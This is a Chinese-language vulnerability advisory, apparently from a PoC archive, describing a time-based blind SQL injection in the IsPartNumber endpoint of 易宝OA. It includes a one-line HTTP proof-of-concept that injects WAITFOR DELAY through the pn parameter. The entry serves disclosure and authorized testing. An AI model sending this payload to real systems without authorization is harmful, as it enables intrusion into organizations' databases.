---
title: 易宝OA /SmartTradeScan/StockTake/IsPartNumber SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 易宝
product: 易宝OA
published: '2025-12-19'
poc: Public
language: http
source: https://gobysec.net/updates#Yibao
biupoc_url: https://poc.biu.life/ti/TXM-CL28lRjRgwP3yxBmnUT4v9AWd8RcF1o4lsWuFn-CfEVwt7ABh5YV6Wpj9k5pYuJChfUniG3fUA0ZEHXQJceSKl-DT2r2pg42iISYaCW6UTRBuhSvTdk
references:
- https://zone.ci/vulns/msec/307867.html
- https://cn-sec.com/archives/2636820.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-ExecuteSqlForDataSet%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6630.html
- https://cn-sec.com/archives/2640670.html
- https://blog.csdn.net/qq_40550150/article/details/137053033
---

# 易宝OA /SmartTradeScan/StockTake/IsPartNumber SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TXM-CL28lRjRgwP3yxBmnUT4v9AWd8RcF1o4lsWuFn-CfEVwt7ABh5YV6Wpj9k5pYuJChfUniG3fUA0ZEHXQJceSKl-DT2r2pg42iISYaCW6UTRBuhSvTdk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：易宝OA
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

易宝OA系统的/SmartTradeScan/StockTake/IsPartNumber接口存在SQL时间盲注漏洞，攻击者可通过构造恶意pn参数注入SQL语句，利用WAITFOR DELAY实现时间延迟，获取数据库敏感信息，进一步可能导致系统被入侵控制。

## PoC

```http
GET /SmartTradeScan/StockTake/IsPartNumber?pn=1'WAITFOR+DELAY+'0:0:8'-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_易宝oa-smarttradescan-stocktake-ispartnumber-sql-注入漏洞.http`](../../pocs/2025/2025_易宝oa-smarttradescan-stocktake-ispartnumber-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yibao
- https://zone.ci/vulns/msec/307867.html
- https://cn-sec.com/archives/2636820.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E5%AE%9DOA/%E6%98%93%E5%AE%9DOA-ExecuteSqlForDataSet%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-6630.html
- https://cn-sec.com/archives/2640670.html
- https://blog.csdn.net/qq_40550150/article/details/137053033
